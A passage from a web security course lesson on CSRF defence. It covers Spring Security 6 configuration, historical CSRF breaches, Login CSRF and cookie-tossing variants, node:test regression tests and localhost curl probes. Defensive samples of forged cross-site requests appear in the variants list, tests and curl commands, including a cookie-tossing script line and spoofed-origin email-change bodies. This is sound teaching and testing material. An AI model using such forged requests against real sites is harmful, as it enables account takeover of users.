Why is <code>CsrfCookieFilter</code> mandatory in Spring Security 6? Because Spring Security 6 loads CSRF tokens <strong>lazily (deferred)</strong> by default — without calling <code>csrfToken.getToken()</code> inside <code>CsrfCookieFilter</code>, Spring never writes the <code>XSRF-TOKEN</code> cookie on the initial response and your SPA immediately hits <code>403 Forbidden</code> on its first <code>POST</code>! Here is the complete Spring Security 6 pattern (illustrative Java code — not executed in this lesson; same defense principles as Demo 3):</p>

<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Spring Security 6 — CSRF protection for a cookie-authenticated SPA</span>
<span class="tok-comment">// (Illustrative code — not run in this lesson; follows Spring Security 6 SPA Reference)</span>
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            .csrf(csrf -&gt; csrf
                <span class="tok-comment">// Exposes XSRF-TOKEN cookie to same-origin SPA JS (session JSESSIONID stays HttpOnly!)</span>
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
                <span class="tok-comment">// Supports Spring Security 6 XOR BREACH protection + raw X-XSRF-TOKEN header</span>
                .csrfTokenRequestHandler(new SpaCsrfTokenRequestHandler())
            )
            <span class="tok-comment">// Required in Spring Security 6: forces deferred CsrfToken to load so XSRF-TOKEN cookie is sent</span>
            .addFilterAfter(new CsrfCookieFilter(), BasicAuthenticationFilter.class)
            .authorizeHttpRequests(auth -&gt; auth
                .requestMatchers("/auth/login", "/public/**").permitAll()
                .anyRequest().authenticated()
            );
        return http.build();
    }
}

final class CsrfCookieFilter extends OncePerRequestFilter {
    @Override
    protected void doFilterInternal(
            HttpServletRequest request, HttpServletResponse response, FilterChain filterChain)
            throws ServletException, IOException {
        CsrfToken csrfToken = (CsrfToken) request.getAttribute("_csrf");
        <span class="tok-comment">// Calling getToken() renders the deferred token into the XSRF-TOKEN Set-Cookie header</span>
        csrfToken.getToken();
        filterChain.doFilter(request, response);
    }
}</code></pre>
<p><em>Quick Java syntax note:</em> <code>@Configuration</code> marks a Spring configuration class; <code>@Bean</code> tells Spring to register the returned <code>SecurityFilterChain</code> object in its application container; and <code>csrf -&gt; csrf.csrfTokenRepository(...)</code> is a Java lambda expression passing a customizer block directly to Spring Security's DSL (the standard Spring Security 6 style replacing the older chained <code>.and()</code> API).</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — copy-pasting <code>.csrf(csrf -&gt; csrf.disable())</code> in Spring Boot while still authenticating with cookies!</strong> Hundreds of quick tutorials disable CSRF the second a <code>POST</code> request returns <code>403 Forbidden</code> in Postman. When is disabling Spring's <code>CsrfFilter</code> actually safe? <strong>Only</strong> when your service is a purely stateless REST API using <code>SessionCreationPolicy.STATELESS</code> that authenticates <em>exclusively</em> via an explicit header like <code>Authorization: Bearer &lt;jwt&gt;</code> and <strong>never reads any auth or refresh cookie</strong>. The moment browsers send cookies (including an <code>HttpOnly</code> refresh cookie at <code>/auth/refresh</code>!), keep CSRF protection ON.</p></div>

<h3>Attacker's lens: historical CSRF breaches, advanced variants, detection, and Chapter 5 map</h3>
<p>CSRF is not an academic curiosity — before anti-CSRF tokens and <code>SameSite</code> became universal, real household-name web apps were hit hard:</p>
<ul>
  <li><strong>Netflix (October 2006):</strong> security researcher Dave Goldsmith (Matasano Security) publicly disclosed CSRF vulnerabilities in Netflix's web application. While a user was logged in, visiting a malicious third-party page could silently forge authenticated requests to add DVDs to the victim's rental queue or modify account settings (including email and shipping details in reported proofs of concept).</li>
  <li><strong>Gmail filter hijacking (2007):</strong> a widely reported CSRF flaw in Gmail's mail-filter creation endpoint allowed a malicious page to silently create an auto-forwarding rule on a logged-in victim's inbox. Because password-reset emails for banks, hosting panels, and domain registrars flow through email, a single silent forwarding filter could cascade into full account takeover across other services.</li>
  <li><strong>YouTube &amp; the birth of the <code>Origin</code> header (2008):</strong> in their 2008 Princeton report <em>"Cross-Site Request Forgeries: Exploitation and Prevention"</em>, William Zeller and Edward W. Felten documented CSRF vulnerabilities across almost every authenticated user action on YouTube (favoriting videos, subscribing, messaging, flagging). Separately in the same year, Stanford researchers Adam Barth, Collin Jackson, and John C. Mitchell published the landmark paper <em>"Robust Defenses for Cross-Site Request Forgery"</em>, analyzing real-world CSRF defenses (including Login CSRF) and proposing the HTTP <code>Origin</code> header — which became a core browser security primitive used across CSRF and CORS (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>) today!</li>
</ul>

<p><strong>Four advanced CSRF variants interviewers love to probe:</strong></p>
<ul>
  <li><strong>Login CSRF:</strong> what if the attacker forges <code>POST /auth/login</code> using <em>the attacker's own credentials</em>? Now the victim's browser is quietly logged into the attacker's account without realizing it! Whatever the victim does next (uploads private files, saves payment cards, runs searches) gets saved directly inside the attacker's account. Defense: enforce <code>Sec-Fetch-Site</code> / <code>Origin</code> checks (and a pre-session CSRF token) on <code>POST /auth/login</code> as well!</li>
  <li><strong>Subdomain Cookie Tossing:</strong> an attacker who finds XSS or takes over a forgotten sibling subdomain (<code>promo.labflow.vn</code>) sets <code>document.cookie = "csrf=attacker123; Domain=labflow.vn; Path=/"</code>, breaking naive unsigned Double-Submit Cookie checks. Defense: use the <code>__Host-</code> cookie prefix (blocks <code>Domain</code> attribute) + HMAC-sign the token with a server secret tied to the session.</li>
  <li><strong>JSON CSRF via <code>text/plain</code>:</strong> already proven in Demo 1 — stopped cleanly by rejecting any non-<code>application/json</code> <code>Content-Type</code> with <code>415 Unsupported Media Type</code>.</li>
  <li><strong>XSS defeats every CSRF defense:</strong> if <code>app.labflow.vn</code> has an XSS bug, attacker JS executes on the exact same origin, passes <code>Sec-Fetch-Site: same-origin</code>, reads the CSRF token from the DOM or cookie, and submits valid requests. Never treat CSRF tokens as a substitute for XSS defense (Chapter 2).</li>
</ul>

<p><strong>How security engineers detect and test CSRF (manual + automated tools):</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Audit cookies &amp; auth mode</span><span class="lz-d">Open Chrome DevTools → <em>Application</em> → <em>Cookies</em>. Confirm every auth/refresh cookie has explicit <code>SameSite=Lax</code> (or <code>Strict</code>), <code>HttpOnly</code>, <code>Secure</code>, and no broad <code>Domain</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Inspect mutating requests</span><span class="lz-d">In the <em>Network</em> tab, trigger email change, delete, or transfer actions. Check: is any mutation using <code>GET</code>? Does removing or altering <code>X-CSRF-Token</code> or sending a foreign <code>Origin</code> return <code>403</code>?</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Test with a local PoC or proxy</span><span class="lz-d">On your own local test app, serve a minimal auto-submitting form from a second local origin (or use <strong>Burp Suite</strong>'s CSRF PoC generator / <strong>OWASP ZAP</strong>'s Anti-CSRF scanner) to confirm the server blocks cross-origin replays.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Automate in CI with SAST + tests</span><span class="lz-d">Run Semgrep/CodeQL rules (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>) to flag <code>csrf().disable()</code> or missing CSRF middleware, and run automated regression tests like Demo 4 on every pull request.</span></div>
</div>

<p><strong>Where Lesson 5.1 fits in Chapter 5 (what browsers help with — and what they don't):</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">5.1</span><div class="lz-nbody"><div class="lz-ntitle">CSRF &amp; SameSite (You are here)</div><div class="lz-nsub">Stopping another website from forging state-changing actions with your user's browser cookies.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.2</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">CORS misconfigurations</a></div><div class="lz-nsub">When sloppy <code>Access-Control-Allow-Origin</code> + <code>Credentials</code> lets an attacker site actually <em>read</em> private responses — making CSRF far worse.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Clickjacking &amp; framing</a></div><div class="lz-nsub">Tricking a user into clicking your real UI inside an invisible <code>&lt;iframe&gt;</code> — which even bypasses CSRF tokens because the click happens inside your own origin!</div></div></div>
  <div class="lz-node"><span class="lz-badge">5.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Security headers checklist</a></div><div class="lz-nsub">Locking down HSTS, <code>X-Content-Type-Options: nosniff</code>, <code>Referrer-Policy</code>, and verifying every header with <code>curl</code>.</div></div></div>
</div>

<h3>Lock it down with automated CSRF regression tests</h3>
<p>Security fixes vanish silently during refactors — someone adds a new route, loosens a CORS rule, or drops a middleware line during a sprint crunch. Write automated tests using Node's built-in <code>node:test</code> runner so CI blocks any PR that reopens CSRF. Run <code>chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</span>
<span class="tok-comment">// Run locally: node --test chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</span>
<span class="tok-comment">// Automated regression test suite locking 7 CSRF guarantees permanently.</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import { createHardenedLabFlowApp } from './03-phong-thu-da-lop-csrf.mjs';

function loginAs(app, username) {
  const res = app.handleRequest({
    method: 'POST',
    path: '/auth/login',
    rawBody: JSON.stringify({ username }),
  });
  assert.equal(res.status, 200);
  const [sidCookie, csrfCookie] = res.headers['Set-Cookie'];
  return {
    sidPair: sidCookie.split(';')[0],
    csrfPair: csrfCookie.split(';')[0],
    sidHeaderFull: sidCookie,
    syncToken: res.body.csrfToken,
    signedToken: res.body.signedCookieToken,
  };
}

test('1. Cookie phien dat du __Host-, HttpOnly, Secure, SameSite=Lax', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  assert.match(an.sidHeaderFull, /^__Host-sid=/);
  assert.match(an.sidHeaderFull, /HttpOnly/i);
  assert.match(an.sidHeaderFull, /Secure/i);
  assert.match(an.sidHeaderFull, /SameSite=Lax/i);
  assert.doesNotMatch(an.sidHeaderFull, /Domain=/i);
});

test('2. Chan request cross-site bang Sec-Fetch-Site va Origin', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const res = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://evil-promo.example',
      'sec-fetch-site': 'cross-site',
      'content-type': 'application/json',
      'x-csrf-token': an.syncToken,
    },
    rawBody: JSON.stringify({ newEmail: 'hacker@evil-promo.example' }),
  });
  assert.equal(res.status, 403);
  assert.equal(res.body.error, 'CSRF_BLOCKED_ORIGIN');
});

test('3. Chan subdomain cung site (promo.labflow.vn) khi thieu same-origin', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const res = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://promo.labflow.vn',
      'sec-fetch-site': 'same-site',
      'content-type': 'application/json',
      'x-csrf-token': an.syncToken,
    },
    rawBody: JSON.stringify({ newEmail: 'sub@promo.labflow.vn' }),
  });
  assert.equal(res.status, 403);
});

test('4. Chan Synchronizer Token thieu hoac thuoc phien nguoi khac', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const binh = loginAs(app, 'binh_sv');
  const res = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': binh.syncToken,
    },
    rawBody: JSON.stringify({ newEmail: 'wrong@fpt.edu.vn' }),
  });
  assert.equal(res.status, 403);
  assert.equal(res.body.error, 'CSRF_TOKEN_INVALID');
});

test('5. Chan form text/plain gia JSON (HTTP 415) va chan GET huy lich (HTTP 405)', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const resText = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'text/plain',
      'x-csrf-token': an.syncToken,
    },
    rawBody: '{"newEmail":"hacker@evil.example","pad":"="}',
  });
  assert.equal(resText.status, 415);

  const resGet = app.handleRequest({
    method: 'GET',
    path: '/api/bookings/cancel?id=42',
    headers: { cookie: an.sidPair },
  });
  assert.equal(resGet.status, 405);
});

test('6. Chan cookie-tossing gia mao khong co chu ky HMAC hop le', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');
  const res = app.handleRequest({
    method: 'POST',
    path: '/api/transfer-points',
    headers: {
      cookie: &#96;&#36;{an.sidPair}; __Host-csrf=tossed.invalid&#96;,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': 'tossed.invalid',
    },
    rawBody: JSON.stringify({ to: 'hacker_sv', points: 50 }),
  });
  assert.equal(res.status, 403);
  assert.equal(res.body.error, 'CSRF_DOUBLE_SUBMIT_INVALID');
});

test('7. Cho phep thao tac hop le voi Synchronizer Token va Signed Double-Submit Cookie', () =&gt; {
  const app = createHardenedLabFlowApp();
  const an = loginAs(app, 'an_sv');

  const okSync = app.handleRequest({
    method: 'POST',
    path: '/api/account/email',
    headers: {
      cookie: an.sidPair,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': an.syncToken,
    },
    rawBody: JSON.stringify({ newEmail: 'an.verified@fpt.edu.vn' }),
  });
  assert.equal(okSync.status, 200);
  assert.equal(okSync.body.newEmail, 'an.verified@fpt.edu.vn');

  const okDouble = app.handleRequest({
    method: 'POST',
    path: '/api/transfer-points',
    headers: {
      cookie: &#96;&#36;{an.sidPair}; &#36;{an.csrfPair}&#96;,
      origin: 'https://app.labflow.vn',
      'sec-fetch-site': 'same-origin',
      'content-type': 'application/json',
      'x-csrf-token': an.signedToken,
    },
    rawBody: JSON.stringify({ to: 'binh_sv', points: 10 }),
  });
  assert.equal(okDouble.status, 200);
  assert.equal(okDouble.body.transferred, 10);
});</code></pre>

<div class="out">✔ 1. Cookie phien dat du __Host-, HttpOnly, Secure, SameSite=Lax (4.058792ms)
✔ 2. Chan request cross-site bang Sec-Fetch-Site va Origin (0.327833ms)
✔ 3. Chan subdomain cung site (promo.labflow.vn) khi thieu same-origin (0.159416ms)
✔ 4. Chan Synchronizer Token thieu hoac thuoc phien nguoi khac (0.650417ms)
✔ 5. Chan form text/plain gia JSON (HTTP 415) va chan GET huy lich (HTTP 405) (0.314042ms)
✔ 6. Chan cookie-tossing gia mao khong co chu ky HMAC hop le (0.223666ms)
✔ 7. Cho phep thao tac hop le voi Synchronizer Token va Signed Double-Submit Cookie (0.182208ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 80.798583</div>

<h3>How teams handle CSRF in production</h3>
<p>When reviewing pull requests during an OJT internship or engineering role, senior reviewers run through a fast, concrete CSRF checklist before approving any new route or auth change:</p>
<ul>
  <li><strong>Global-by-default middleware:</strong> apply CSRF + <code>Sec-Fetch-Site</code>/<code>Origin</code> middleware globally across all cookie-authenticated mutating routes instead of remembering to add it per controller. Any exception (such as an external payment webhook verified by HMAC signature) must be explicitly documented and allowlisted.</li>
  <li><strong>Audit every cookie-reading route:</strong> even in JWT apps, remember that <code>POST /auth/refresh</code> and <code>POST /auth/logout</code> read cookies — guard them with <code>SameSite=Lax</code>, <code>Path=/auth</code>, and <code>Origin</code>/<code>Sec-Fetch-Site</code> validation.</li>
  <li><strong>Ban common half-fixes in code review:</strong> compare the six "looks fixed, actually broken" mistakes against the real production fix below:</li>
</ul>

<table>
  <thead>
    <tr>
      <th>Looks fixed — actually NOT enough</th>
      <th>Why an attacker bypasses it</th>
      <th>Correct production defense</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Switching endpoint from <code>GET</code> to <code>POST</code> only</td>
      <td>Hidden HTML <code>&lt;form method="POST"&gt;</code> submits cross-site with zero preflight</td>
      <td><code>SameSite=Lax</code> + <code>Sec-Fetch-Site</code>/<code>Origin</code> + CSRF token</td>
    </tr>
    <tr>
      <td>Relying on <code>SameSite=Lax</code> alone (or omitting <code>SameSite</code>)</td>
      <td>Omitting <code>SameSite</code> leaves Firefox &amp; Safari unprotected (neither defaults to <code>Lax</code>) plus Chrome's 2-min <code>Lax+POST</code> window; explicit <code>Lax</code> still misses top-level <code>GET</code> mutations and sibling subdomains (<code>same-site</code>)</td>
      <td>Declare <code>SameSite=Lax</code> explicitly AND enforce server-side origin/CSRF token checks</td>
    </tr>
    <tr>
      <td>Checking <code>referer.includes('labflow.vn')</code> or allowing missing <code>Referer</code></td>
      <td>Bypassed by <code>https://evil.example/?labflow.vn</code> or <code>&lt;meta name="referrer" content="no-referrer"&gt;</code></td>
      <td>Parse URL and compare exact <code>origin === 'https://app.labflow.vn'</code> + fail closed when missing</td>
    </tr>
    <tr>
      <td>Accepting JSON bodies without checking <code>Content-Type</code></td>
      <td>HTML form with <code>enctype="text/plain"</code> sends valid JSON with no CORS preflight</td>
      <td>Strictly require <code>Content-Type: application/json</code> (return <code>415</code> otherwise)</td>
    </tr>
    <tr>
      <td>Unsigned Double-Submit Cookie (without <code>__Host-</code> or HMAC)</td>
      <td>Compromised sibling subdomain tosses its own matching cookie + header</td>
      <td>HMAC-sign token bound to session + use <code>__Host-</code> prefix (or Synchronizer Token)</td>
    </tr>
    <tr>
      <td>Validating a global static CSRF token or comparing with <code>===</code></td>
      <td>Any attacker fetches the shared token once, or leaks bytes via timing side channels</td>
      <td>Per-session 256-bit random/HMAC token rotated on login, verified via <code>crypto.timingSafeEqual</code></td>
    </tr>
  </tbody>
</table>

<p><strong>Smoke-test any local Express or Spring server in 10 seconds with <code>curl</code>:</strong> before opening a PR, send two quick probes against your running local server (illustrative bash commands — swap in your own URL and session cookie) and verify that <strong>both</strong> return <code>HTTP/1.1 403 Forbidden</code>:</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Forged cross-site Origin + Sec-Fetch-Site — must be blocked with HTTP 403</span>
curl -i -X POST http://localhost:3000/api/account/email &#92;
  -H 'Origin: https://evil.example' &#92;
  -H 'Sec-Fetch-Site: cross-site' &#92;
  -H 'Content-Type: application/json' &#92;
  -H 'Cookie: sid=&lt;your_session_cookie&gt;' &#92;
  -d '{"newEmail":"hacker@evil.example"}'

<span class="tok-comment"># 2. Valid same-origin headers, but missing X-CSRF-Token — must ALSO return HTTP 403</span>
curl -i -X POST http://localhost:3000/api/account/email &#92;
  -H 'Origin: http://localhost:3000' &#92;
  -H 'Sec-Fetch-Site: same-origin' &#92;
  -H 'Content-Type: application/json' &#92;
  -H 'Cookie: sid=&lt;your_session_cookie&gt;' &#92;
  -d '{"newEmail":"hacker@evil.example"}'</code></pre>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>"Modern browsers default to <code>SameSite=Lax</code> now — do we still need CSRF tokens?"</strong><br>
  <em>Concise answer:</em> Yes — for two reasons. First, <strong>only Chrome/Edge (Chromium) default to <code>SameSite=Lax</code></strong> when omitted; Firefox and Safari do <em>not</em>, so you must always declare <code>SameSite=Lax</code> explicitly. Second, even with explicit <code>SameSite=Lax</code>, you still need server-side defense in depth because <code>SameSite=Lax</code> still attaches cookies on top-level cross-site <code>GET</code> navigations, provides zero protection against a compromised sibling subdomain (<code>promo.labflow.vn</code> is <em>same-site</em> with <code>app.labflow.vn</code>, defeating even <code>SameSite=Strict</code>), leaves a 2-minute <code>Lax+POST</code> window in Chrome if omitted, and does not apply to <code>SameSite=None</code> flows. Pairing explicit <code>SameSite=Lax</code> with <code>Sec-Fetch-Site</code>/<code>Origin</code> validation and per-session CSRF tokens closes every gap.</li>
  <li><strong>"What is the difference between XSS and CSRF, and does <code>HttpOnly</code> stop CSRF?"</strong><br>
  <em>Concise answer:</em> XSS runs attacker JavaScript <em>inside</em> your site's origin and can read responses, DOM, and <code>localStorage</code>; CSRF triggers forged requests from <em>another</em> site by abusing the browser's automatic cookie attachment, without reading responses. <code>HttpOnly</code> does <strong>not</strong> stop CSRF because JavaScript never needs to read the cookie — the browser itself stamps the <code>HttpOnly</code> cookie onto the forged request automatically.</li>
  <li><strong>"Our SPA sends <code>Authorization: Bearer &lt;jwt&gt;</code> — are we completely immune to CSRF?"</strong><br>
  <em>Concise answer:</em> Routes authenticated <em>exclusively</em> via an explicit <code>Authorization: Bearer</code> header (with the access token kept in memory, never falling back to cookies) are naturally immune because browsers never attach custom headers automatically on cross-site forms. <em>However</em>, if your app stores a refresh token in an <code>HttpOnly</code> cookie (the recommended pattern from Lesson 4.3), then <code>/auth/refresh</code> and <code>/auth/logout</code> <strong>still</strong> read a cookie and must be protected with <code>SameSite=Lax</code>, <code>Path=/auth</code>, and <code>Sec-Fetch-Site</code>/<code>Origin</code> checks!</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <p><strong>Task — Stop Login CSRF on LabFlow and prove it with a new test:</strong> Look at <code>/auth/login</code> inside <code>chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</code> right now — notice that it runs <em>before</em> the <code>checkOriginAndFetchMetadata</code> guard! That means an attacker site could forge a cross-site login request forcing a victim into the attacker's account (Login CSRF).</p>
  <ol>
    <li>Run <code>node chay/sec-5-1-csrf/01-csrf-loi-va-khai-thac.mjs</code> and <code>node chay/sec-5-1-csrf/02-samesite-va-diem-mu.mjs</code> locally and inspect every output line.</li>
    <li>Open <code>chay/sec-5-1-csrf/03-phong-thu-da-lop-csrf.mjs</code> and locate the <code>// TODO</code> comment inside <code>createHardenedLabFlowApp</code> → <code>handleRequest</code> on the <code>POST /auth/login</code> branch. Harden it so it rejects browser cross-origin login attempts while still allowing non-browser clients (mobile apps, <code>curl</code>, and the existing <code>loginAs()</code> helper in Demo 4). <em>Hint:</em> mobile apps and <code>curl</code> do not send <code>Sec-Fetch-Site</code> or <code>Origin</code>, so only reject when those headers <strong>are present</strong> and untrusted (<code>cross-site</code>/<code>same-site</code>, or an <code>Origin</code> other than <code>allowedOrigin</code> — which automatically blocks <code>Origin: null</code> from sandboxed iframes too!). Sample 4-line guard to add at the top of the <code>/auth/login</code> branch:
<pre><code class="language-javascript">const fetchSite = (normHeaders['sec-fetch-site'] || '').toLowerCase();
const origin = normHeaders.origin;
if ((fetchSite &amp;&amp; fetchSite !== 'same-origin' &amp;&amp; fetchSite !== 'none') || (origin &amp;&amp; origin !== allowedOrigin)) {
  return { status: 403, headers: {}, body: { error: 'LOGIN_CSRF_BLOCKED' } };
}</code></pre>
    </li>
    <li>Open <code>chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</code> and add Test #8 sending a cross-site <code>POST /auth/login</code> with <code>origin: 'https://evil-promo.example'</code> and <code>'sec-fetch-site': 'cross-site'</code>, asserting <code>res.status === 403</code> and <code>res.body.error === 'LOGIN_CSRF_BLOCKED'</code> while existing same-origin logins still pass.</li>
    <li>Run <code>node --test chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</code> to verify every existing test plus your new Login CSRF test passes.</li>
  </ol>
  <p><strong>Done when:</strong> <code>node --test chay/sec-5-1-csrf/04-test-hoi-quy-csrf.mjs</code> prints <code>tests 8</code>, <code>pass 8</code>, <code>fail 0</code>, and you can explain in one sentence why <code>POST /auth/login</code> also needs CSRF protection.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">CSRF (Cross-Site Request Forgery)</span><span class="v">An attack that tricks a logged-in user's browser into sending an unintended state-changing request with auto-attached cookies.</span></div>
  <div class="kv"><span class="k">SameSite=Lax</span><span class="v">Cookie attribute that blocks cookies on cross-site POST forms and subrequests while allowing top-level safe GET navigations.</span></div>
  <div class="kv"><span class="k">Same-Site vs. Same-Origin</span><span class="v">Same-Site compares <code>scheme + eTLD+1</code> (sibling subdomains match); Same-Origin requires exact <code>scheme + host + port</code>.</span></div>
  <div class="kv"><span class="k">Synchronizer Token Pattern</span><span class="v">Stateful CSRF defense storing an unpredictable per-session token on the server and verifying it on every mutating request.</span></div>
  <div class="kv"><span class="k">Signed Double-Submit Cookie</span><span class="v">Stateless CSRF defense pairing a <code>__Host-</code> cookie and request header signed with HMAC-SHA256 tied to the session.</span></div>
  <div class="kv"><span class="k">Fetch Metadata (<code>Sec-Fetch-Site</code>)</span><span class="v">Unforgeable browser request header stating whether a request is <code>same-origin</code>, <code>same-site</code>, <code>cross-site</code>, or <code>none</code>.</span></div>
  <div class="kv"><span class="k">Cookie Tossing</span><span class="v">A compromised sibling subdomain planting a domain-scoped cookie onto another subdomain to bypass unsigned Double-Submit checks.</span></div>
  <div class="kv"><span class="k">Login CSRF</span><span class="v">Forcing a victim's browser to log into the attacker's account so the victim unknowingly saves private data there.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>CSRF exploits the browser's automatic attachment of cookies (including <code>HttpOnly</code> cookies) — the attacker never reads your cookie, only rides your active session from another page.</li>
  <li><code>POST</code> and JSON alone do not stop CSRF: plain HTML forms fire cross-site without a CORS preflight, and <code>enctype="text/plain"</code> smuggles valid JSON whenever a server skips strict <code>Content-Type: application/json</code> validation.</li>
  <li>Explicit <code>SameSite=Lax</code> changed the game by killing casual cross-site <code>POST</code> form CSRF (remember: Firefox and Safari do not default to <code>Lax</code> when omitted!), yet still leaves real blind spots: state-changing <code>GET</code>, sibling subdomains (<code>same-site</code> defeats even <code>SameSite=Strict</code>!), Chrome's 2-minute <code>Lax+POST</code> window if omitted, and <code>SameSite=None</code> flows.</li>
  <li>Build defense in depth: explicit <code>__Host-</code> + <code>SameSite=Lax</code> cookies + safe <code>GET</code> semantics + <code>Sec-Fetch-Site</code>/exact <code>Origin</code> checks + Synchronizer Token or HMAC-Signed Double-Submit Cookie verified with <code>crypto.timingSafeEqual</code>.</li>
  <li>In Node.js, never install the deprecated <code>csurf</code> package; in Spring Boot 3 / Spring Security 6, keep <code>CsrfFilter</code> enabled for every cookie-authenticated app (pairing <code>SpaCsrfTokenRequestHandler</code> with <code>CsrfCookieFilter</code> so deferred tokens are sent to SPAs) and only disable it for purely stateless Bearer-only APIs.</li>
  <li>Lock CSRF protection with automated <code>node:test</code> regression tests in CI so no future route or refactor quietly reopens the vulnerability.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Request Forgery Prevention Cheat Sheet</span><span class="lc-sub">The authoritative reference for Synchronizer Tokens, Signed Double-Submit Cookies, Fetch Metadata, and SameSite caveats.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/csrf" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — CSRF</span><span class="lc-sub">Deep interactive labs covering SameSite bypasses, method override, Referer validation bugs, and token flaws.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/352.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-352: Cross-Site Request Forgery (CSRF)</span><span class="lc-sub">Official weakness specification, attack prerequisites, and mitigation taxonomy referenced in security audits.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Sec-Fetch-Site" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Sec-Fetch-Site (Fetch Metadata)</span><span class="lc-sub">Exact browser rules for same-origin, same-site, cross-site, and none values used in modern server-side CSRF guards.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie" target="_blank" rel="noopener">
  <span class="lc-ico">🍪</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Set-Cookie</span><span class="lc-sub">Official specification reference for SameSite=Lax/Strict/None, __Host- cookie prefixes, and browser enforcement rules.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/servlet/exploits/csrf.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference — Cross Site Request Forgery (CSRF)</span><span class="lc-sub">Official Spring Security 6 guide covering CsrfFilter, BREACH XOR protection, and SpaCsrfTokenRequestHandler.</span></span>
</a>
<a class="link-card" href="/courses/authentication" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Further reading: Authentication Course</span><span class="lc-sub">Explore full login, session cookie, OAuth state parameters (which also defend against Login/OAuth CSRF!), and refresh flows.</span></span>
</a>
<a class="link-card" href="/courses/spring-boot" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Further reading: Spring Boot Course</span><span class="lc-sub">Build complete Spring Boot 3 backends with Spring Security filter chains, controllers, and automated MockMvc security tests.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 5 · Bài 5.1 · CSRF, CORS và clickjacking</span>
